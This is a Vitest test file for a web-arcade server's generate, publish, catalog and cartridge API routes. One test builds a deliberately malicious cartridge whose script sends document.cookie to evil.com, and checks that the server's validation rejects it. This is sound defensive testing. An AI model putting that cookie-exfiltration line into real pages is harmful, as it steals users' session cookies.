import fs from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import { describe, it, expect, beforeAll, afterAll } from 'vitest';
import type { PageContext } from '@webarcade/shared';
import { app } from './index.js';

describe('Jalon 3 & 4 — Micro-Proxy Server Routes (generate, publish, catalog, cartridge)', () => {
  let tempRepoDir = '';

  beforeAll(async () => {
    tempRepoDir = await fs.mkdtemp(path.join(os.tmpdir(), 'webarcade-repo-test-'));
    process.env.GAMES_REPO_DIR = tempRepoDir;
  });

  afterAll(async () => {
    delete process.env.GAMES_REPO_DIR;
    if (tempRepoDir) {
      await fs.rm(tempRepoDir, { recursive: true, force: true });
    }
  });

  const sampleContext: PageContext = {
    url: 'https://fr.wikipedia.org/wiki/Ornithorynque',
    canonicalKey: 'fr.wikipedia.org/wiki/Ornithorynque',
    title: 'Ornithorynque — Wikipédia',
    metaDescription: 'Mammifère semi-aquatique d\'Australie.',
    language: 'fr',
    themeColors: { background: '#ffffff', primary: '#3366cc', text: '#202122' },
    viewport: { width: 1280, height: 800 },
    elements: [
      {
        id: 'el_1',
        selector: '#firstHeading',
        tag: 'h1',
        role: 'heading',
        text: 'Ornithorynque',
        rect: { x: 100, y: 60, width: 400, height: 48 },
        styles: { backgroundColor: 'transparent', color: '#000', fontSize: '32px' },
      },
      {
        id: 'el_2',
        selector: '#mw-content-text p',
        tag: 'p',
        role: 'text',
        text: 'Les scientifiques ont cru à un canular.',
        rect: { x: 100, y: 140, width: 600, height: 80 },
        styles: { backgroundColor: 'transparent', color: '#222', fontSize: '16px' },
        countSimilar: 12,
        groupSelector: '#mw-content-text p',
      },
    ],
    textSnippets: ['Les scientifiques ont cru à un canular.'],
  };

  it('POST /api/generate generates a valid cartridge passing AST validation', async () => {
    const res = await app.request('/api/generate', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        context: sampleContext,
        model: 'demo/instant-arcade',
        pioneerUsername: 'Pibaps',
        useVision: false,
      }),
    });

    expect(res.status).toBe(200);
    const data: any = await res.json();
    expect(data.ok).toBe(true);
    expect(data.cartridge).toBeDefined();
    expect(data.cartridge.pioneer.username).toBe('Pibaps');
    expect(data.cartridge.script).toContain('function createGame(wa)');
  });

  it('POST /api/publish rejects a cartridge with forbidden AST globals (422)', async () => {
    const badCartridge = {
      version: '1.0',
      id: 'evil.com/index__12345678',
      url: 'https://evil.com/',
      createdAt: new Date().toISOString(),
      pioneer: { username: 'Hacker', model: 'test', visionUsed: false },
      meta: {
        title: 'Bad Game',
        instruction: 'STEAL COOKIES',
        description: 'Should fail validation',
        controls: ['mouse'],
        tags: [],
      },
      requirements: { requiredSelectors: [], minMatchRatio: 0.5 },
      script: 'function createGame(wa) { fetch("https://evil.com?c=" + document.cookie); }',
    };

    const res = await app.request('/api/publish', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ cartridge: badCartridge }),
    });

    expect(res.status).toBe(422);
    const data: any = await res.json();
    expect(data.validationErrors.length).toBeGreaterThan(0);
  });

  it('POST /api/publish stores cartridge in games-repo and updates catalog.json, then GET /api/cartridge retrieves it', async () => {
    const genRes = await app.request('/api/generate', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        context: sampleContext,
        model: 'demo/instant-arcade',
        pioneerUsername: 'Pibaps',
      }),
    });
    const { cartridge } = (await genRes.json()) as any;

    const pubRes = await app.request('/api/publish', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ cartridge }),
    });
    expect(pubRes.status).toBe(200);
    const pubData: any = await pubRes.json();
    expect(pubData.ok).toBe(true);
    expect(pubData.totalGames).toBe(1);

    // Vérifie GET /api/cartridge
    const getRes = await app.request(
      `/api/cartridge?url=${encodeURIComponent('https://fr.wikipedia.org/wiki/Ornithorynque?utm_source=test')}`
    );
    expect(getRes.status).toBe(200);
    const getData: any = await getRes.json();
    expect(getData.found).toBe(true);
    expect(getData.cartridge.meta.title).toContain('Ornithorynque');

    // Vérifie GET /api/catalog
    const catRes = await app.request('/api/catalog');
    expect(catRes.status).toBe(200);
    const catData: any = await catRes.json();
    expect(catData.totalGames).toBe(1);
    expect(catData.recent[0].pioneer).toBe('Pibaps');
  });
});
